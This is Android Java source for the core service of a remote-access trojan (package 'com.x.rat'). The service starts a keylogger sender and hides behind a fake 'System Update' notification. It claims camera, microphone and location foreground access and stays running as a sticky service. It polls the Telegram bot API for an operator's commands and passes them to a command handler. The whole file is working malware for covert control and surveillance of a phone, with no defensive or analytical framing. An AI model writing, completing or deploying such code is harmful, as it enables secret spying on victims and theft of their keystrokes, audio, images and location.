package com.x.rat;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;
import org.json.JSONArray;
import org.json.JSONObject;
import java.util.concurrent.atomic.AtomicBoolean;

public class BotService extends Service {

    private final AtomicBoolean running = new AtomicBoolean(true);
    private long offset;
    private CommandHandler handler;

    @Override
    public void onCreate() {
        super.onCreate();
        offset = Prefs.getOffset(this);
        handler = new CommandHandler(this);
        startFg();
        new Thread(new KeylogSender(this)).start();
    }

    private void startFg() {
        Notification n;
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm.getNotificationChannel("sys") == null) {
                NotificationChannel ch = new NotificationChannel("sys", "Sync", NotificationManager.IMPORTANCE_MIN);
                ch.setShowBadge(false);
                ch.setSound(null, null);
                ch.enableVibration(false);
                nm.createNotificationChannel(ch);
            }
            n = new Notification.Builder(this, "sys")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setContentTitle("System Update")
                .setContentText("Syncing services...")
                .setOngoing(true)
                .build();
        } else {
            n = new Notification.Builder(this)
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setContentTitle("System Update")
                .setContentText("Syncing services...")
                .setOngoing(true)
                .build();
        }

        int type = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC;
        if (Build.VERSION.SDK_INT >= 30) {
            try {
                type = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                     | ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
                     | ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                     | ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION;
            } catch (Throwable ignored) {}
        }
        try {
            if (Build.VERSION.SDK_INT >= 29) startForeground(1, n, type);
            else startForeground(1, n);
        } catch (Exception e) { startForeground(1, n); }
    }

    @Override
    public int onStartCommand(Intent i, int f, int s) {
        new Thread(this::pollLoop, "poll").start();
        return START_STICKY;
    }

    private void pollLoop() {
        while (running.get()) {
            try {
                String resp = Telegram.httpGet(Telegram.API + "/getUpdates?timeout=25&offset=" + offset);
                JSONObject j = new JSONObject(resp);
                if (!j.optBoolean("ok")) {
                    Thread.sleep(3000);
                    continue;
                }
                JSONArray arr = j.getJSONArray("result");
                for (int k = 0; k < arr.length(); k++) {
                    JSONObject upd = arr.getJSONObject(k);
                    offset = upd.getLong("update_id") + 1;
                    Prefs.setOffset(this, offset);

                    // 1. Handle normal text messages
                    JSONObject msg = upd.optJSONObject("message");
                    if (msg != null) {
                        long chat = msg.getJSONObject("chat").getLong("id");
                        if (!String.valueOf(chat).equals(Telegram.CHAT)) continue;
                        String text = msg.optString("text", "");
                        if (!text.isEmpty()) {
                            try { handler.handle(chat, text, msg); }
                            catch (Exception e) { Telegram.sendText(chat, "handler err: " + e.getMessage()); }
                        }
                    }

                    // 2. Handle Inline Keyboard button clicks
                    JSONObject callback = upd.optJSONObject("callback_query");
                    if (callback != null) {
                        String cbId = callback.getString("id");
                        JSONObject cbMsg = callback.getJSONObject("message");
                        long chat = cbMsg.getJSONObject("chat").getLong("id");
                        if (!String.valueOf(chat).equals(Telegram.CHAT)) continue;
                        
                        String data = callback.getString("data");
                        try {
                            handler.handleMenu(chat, data, cbId);
                        } catch (Exception e) {
                            Telegram.sendText(chat, "menu err: " + e.getMessage());
                        }
                    }
                }
            } catch (Exception e) {
                Log.e("BotService", "poll", e);
                try { Thread.sleep(3000); } catch (Exception ignored) {}
            }
        }
    }

    @Override
    public IBinder onBind(Intent i) { return null; }

    @Override
    public void onDestroy() {
        running.set(false);
        super.onDestroy();
    }
    }
